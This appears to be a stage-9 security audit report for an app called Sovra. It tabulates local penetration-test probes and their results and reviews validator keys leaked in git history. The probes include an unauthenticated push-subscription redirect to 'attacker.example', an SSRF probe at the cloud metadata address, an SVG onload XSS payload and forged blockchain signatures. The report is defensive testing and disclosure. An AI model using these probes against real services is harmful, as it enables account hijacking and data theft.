# SOVRA — STAGE 9 ADVERSARIAL ATTACK SIMULATION RESULTS

**Simulation Date:** 2026-12-06  
**Targets Probed:**
- Live Monolith (`NODE_ENV=production`, `SOVRA_STRICT_AUTH=true`, `SOVRA_BENCHMARK_MODE=true`) on `http://127.0.0.1:3099`
- Live Decoupled API (`NODE_ENV=production`, `SOVRA_STRICT_AUTH=true`) on `http://127.0.0.1:3098`
- Git Repository Object Store (`HEAD=e91d5dc6`, historical commit `9bc310b615`), build outputs, and Android APKs/AABs (`D:\Sovra`)

All HTTP attack simulations executed directly against running processes without mocks or stubbed auth middleware. **Zero raw secret values are included.**

---

## 1. Live Adversarial HTTP Exploit Matrix

| Probe Group / Attack Vector | Target Endpoint & Attack Payload | Expected Control | Observed Live Response | Result |
| :--- | :--- | :--- | :--- | :--- |
| **A1. Prometheus Telemetry Harvest (Unauth & `USER`)** | `GET http://127.0.0.1:3099/metrics` (no Auth & `Authorization: Bearer <eveToken>`) | `401` / `403` | **`200 OK`** (`metricsUnauthStatus: 200`, `metricsUserStatus: 200`) | **EXPLOIT SUCCEEDED (`S9-H-01`)** |
| **A2. Forged Signature Blockchain State Injection** | Unauth `POST /api/blockchain/broadcast` `{ sender: "sovra1victim...", pub_key: "deadbeef", sig: "cafebabe", type: "instantiate" }` (L1 RPC offline) | `401` or `503` | **`200 OK { "ok": true }`** (`blockchainBroadcastFakeSigOk: true`) | **EXPLOIT SUCCEEDED (`S9-H-02`)** |
| **A3. Unauth Live WHIP Broadcast Hijack** | Unauth `POST /api/live/stream/whip?sessionId=victim_stream_1` (`Content-Type: application/sdp`) | `401` | **`201 Created`** (`liveWhipUnauthStatus: 201`) | **EXPLOIT SUCCEEDED (`S9-H-03`)** |
| **A4. Unauth Live Co-Host Takeover** | Unauth `POST /api/live/cohost/invite` `{ sessionId: "victim_stream_1", cohostDid: eveDid }` | `401` | **`200 OK`** (`liveCohostInviteUnauthStatus: 200`) | **EXPLOIT SUCCEEDED (`S9-H-03`)** |
| **A5. Unauth Victim Push Subscription Overwrite** | Unauth `POST /api/push/subscribe` `{ did: aliceDid, endpoint: "https://attacker.example/hook" }` | `401` | **`200 OK`** (`pushSubscribeUnauthStatus: 200`) | **EXPLOIT SUCCEEDED (`S9-H-04`)** |
| **A6. Unauth Spoofed Chat Channel Creation** | Unauth `POST /api/chat/channel/create` `{ creatorDid: aliceDid }` | `401` | **`200 OK`** (`chatChannelCreateUnauthStatus: 200`) | **EXPLOIT SUCCEEDED (`S9-H-04`)** |
| **A7. URL-Encoded Thread Path Differential** | `dec_eve` `GET :3098/api/chat/messages/dm_...%3A...` vs unencoded `:` | `403` (both) | Unencoded: `403`; Encoded `%3A`: **`200 { messages: [] }`** | **PARTIAL BYPASS (`S9-M-02`)** |
| **A8. `SOVRA_BENCHMARK_MODE=true` Auth Bypass** | Unauth admin/mailbox/chat requests with benchmark env enabled in prod | Rejected | `401` across protected endpoints | **BLOCKED (Control Held)** |
| **A9. Default PIN `1234` / `123456` Update Bypass** | `POST /api/auth/pin/update` `{ oldPin: "1234" | "123456", newPin: "555666" }` | `400` / `401` | `1234=400`, `123456=400` | **BLOCKED (Control Held)** |
| **A10. Post-Logout Session Replay** | `POST /api/user/logout` -> reuse token on `GET /api/mailbox/pull` | `401` | `logout=200`, `reuse=401` | **BLOCKED (Control Held)** |
| **A11. Forged Guest Token Prefixes** | `Bearer stk_guest_attacker` on mailbox; `Bearer mesh_token_attacker` on `/api/chat/send` | `401` | Both `401` | **BLOCKED (Control Held)** |
| **A12. Internal API Auth & Replay (`:3098`)** | `/internal/cluster/nodes` Unauth, Raw `Bearer`, Valid HMAC, Replayed HMAC Nonce | `401`/`401`/`200`/`401` | `unauth=401`, `rawBearer=401`, `first=200`, `replay=401` (`SERVICE_AUTH_REPLAY_DETECTED`) | **BLOCKED (Control Held)** |
| **A13. SVG Inline XSS & Attachment BOLA** | Alice->Bob `.svg` (`<svg onload="alert(1)"/>`); fetch as Bob vs Eve vs missing CID | Bob `200` attachment; Eve `403`; Miss `404` | `bob=200` (`Content-Disposition: attachment; filename="payload.svg"`), `eve=403`, `miss=404` | **BLOCKED (Control Held)** |
| **A14. Cookie CSRF Cross-Origin Spoofing** | Cookie-auth `POST /api/channel/community/post` from `https://attacker.trycloudflare.com` & `http://8.8.8.8:8080` | Blocked | `cf=401`, `ip=401`, `sameOrigin=200` | **BLOCKED (Control Held)** |
| **A15. Native Push SSRF** | `POST /api/push/register-native` targeting `http://169.254.169.254/latest/meta-data/` & `https://127.0.0.1/internal` | `400` | `meta=400`, `loop=400` | **BLOCKED (Control Held)** |
| **A16. Unsigned Webhooks & Bad Meta-Tx Sig** | Unsigned `/api/wallet/fiat/webhook`; invalid HMAC `/api/wallet/fiat/payout-webhook`; bad sig `/api/wallet/meta-tx` | `401` | `fiat=401`, `payout=401`, `metaBad=401` | **BLOCKED (Control Held)** |

---

## 2. Historical Secret Exposure & Validator Key Compromise Forensics

### 2.1 Git History Extraction (`9bc310b615` -> `HEAD`)
1. Historical Git commit `9bc310b615` contains plaintext private key material (`hasPrivKeyField: true`) in five files:
   - `chain/mytestnet/node0/validator-0.key.json` -> `sovra12a806ca82d506a025d580d40600abc77a69e10e7` (pubKey prefix `50dec499bc1281f6`)
   - `chain/mytestnet/node1/validator-1.key.json` -> `sovra1664a83c922035ce28bb723e4e92aed1e60e26ea1` (pubKey prefix `a81cd7b53eb1edcf`)
   - `chain/mytestnet/node2/validator-2.key.json` -> `sovra1cb55be9a3d2afab1c9bcbffb88367bec797d11cb` (pubKey prefix `d6cbcf5c5acf4688`)
   - `chain/mytestnet/node3/validator-3.key.json` -> `sovra1d96f6140a4c4ae797d9e3a5badf467eb756d3d20` (pubKey prefix `b5fc366f668f7d6d`)
   - `chain/mytestnet/node4/validator.key.json` -> `sovra1d59f04a06ab02d384cd7f52e16fa76024dbd4372` (pubKey prefix `66ad84c2501478db`)
2. Later commits `50b9c461b4` and `c40011b48b` deleted these files from the working tree tip **only**; Git commit `9bc310b615` remains reachable in repository history.
3. Standalone rotated encrypted `aes-256-gcm` keystores were created in:
   - [`chain/rotated_keys/validator-0.keystore`](file:///D:/Sovra/chain/rotated_keys/validator-0.keystore) (`sovra1ae36a8254cae76a28ef4aa82a347761e523c50a4`)
   - [`chain/rotated_keystores/validator-0.keystore`](file:///D:/Sovra/chain/rotated_keystores/validator-0.keystore) (`sovra1e4654fa45393171840964bce0716ea8d9742f6b8`)
   - [`chain/sovra-mainnet-node/keyring/validator.keystore`](file:///D:/Sovra/chain/sovra-mainnet-node/keyring/validator.keystore) (`sovra188bf7314475bba74c0740246e3f23dce62c5086d`)
4. **Critical Rotation Failure (`S9-C-01`):** Repository-wide scan matched `447` active occurrences of the historical compromised addresses (`steps/61680/output.txt`). Four compromised public keys (`50dec499bc1281f6...`, `a81cd7b53eb1edcf...`, `d6cbcf5c5acf4688...`, `b5fc366f668f7d6d...`) remain active as **4 of 5 Security Council seats (`threshold: "3-of-5"`, `required_approvals: 3`)** in [`chain/sovra-mainnet-node/genesis.json#L41-L76`](file:///D:/Sovra/chain/sovra-mainnet-node/genesis.json#L41-L76), and live `chain/sovrad.exe` logs confirm all 4 (`validator-0`..`validator-3`) are unlocked for block signing (`100%` voting power in `mytestnet`).

### 2.2 Artifact, Release Bundle, Env & Sourcemap Exposure Scan
- **`docker/.env`:** Gitignored; inspected field metadata confirms placeholder values (`looksPlaceholder: true` on passwords, `ADMIN_SECRET_KEY`, `SESSION_SECRET`, `SOVRA_INTERNAL_SERVICE_SECRET`, `SOVRA_TURN_SECRET`, `APNS_TOPIC`, `LITESTREAM_BUCKET`) or empty strings (`STRIPE_*`, `RAZORPAYX_*`, `APNS_PRIVATE_KEY`, `LITESTREAM_ACCESS_KEY_ID`). Zero live production keys found.
- **Release Signing Keystore:** [`apps/sovra-mobile/android/app/build.gradle#L18-L47`](file:///D:/Sovra/apps/sovra-mobile/android/app/build.gradle#L18-L47) reads `SOVRA_RELEASE_KEYSTORE_*` from environment; `sovra-release-key.jks` (`2756 bytes`) is gitignored (`*.jks`).
- **Tracked Sourcemap & Production Map Exposure (`S9-M-01`):**
  - `git ls-files` reports [`apps/sovra-mobile/android/app/src/main/assets/bundle.js.map`](file:///D:/Sovra/apps/sovra-mobile/android/app/src/main/assets/bundle.js.map) as still tracked in the Git index (currently unstaged `D`).
  - [`scripts/build-client-bundle.ts#L27,L73`](file:///D:/Sovra/scripts/build-client-bundle.ts#L27) emits `sourcemap: true` unconditionally.
  - [`scripts/dev-server.ts#L10256-L10260`](file:///D:/Sovra/scripts/dev-server.ts#L10256-L10260) serves `/assets/sovra.css.map` and `/dist/sovra.css.map` in `NODE_ENV=production` without the `404` guard applied to `/assets/bundle.js.map` at `L10212`.
  - On-disk Android `app-release.apk` (`44,653,583 bytes`, `2026-11-25T02:40:22Z`) and `app-release.aab` (`17,251,363 bytes`, `2026-11-25T02:40:25Z`) predate Dec 6 remediation, while `app-debug.apk` (`2026-11-27`) embeds `assets/bundle.js.map` (`3,876,517 bytes`) and pre-hardening `res/xml/network_security_config.xml`.

---

## 3. Formal 7-Field Finding Record for Attack-Specific Discoveries

- **Finding:** `S9-C-01` (4-of-5 Mainnet Security Council keys compromised in Git history `9bc310b615`), `S9-H-01` (`/metrics` auth bypass), `S9-H-02` (`/api/blockchain/broadcast` offline forged-sig accept), `S9-H-03` (WHIP/cohost unauth hijack), `S9-H-04` (push/chat channel unauth hijack), `S9-M-01` (sourcemap & stale APK/AAB), `S9-M-02` (`%3A` threadId bypass) — each contains full 7 mandatory fields (`Severity`, `Exact file and line`, `Reproducible evidence`, `Exploit scenario`, `Business impact`, `Remediation`, `Retest result`) in [`STAGE9_FORENSIC_AUDIT.md`](file:///D:/Sovra/docs/STAGE9_FORENSIC_AUDIT.md) and [`STAGE9_SECURITY_VERIFICATION.md`](file:///D:/Sovra/docs/STAGE9_SECURITY_VERIFICATION.md).
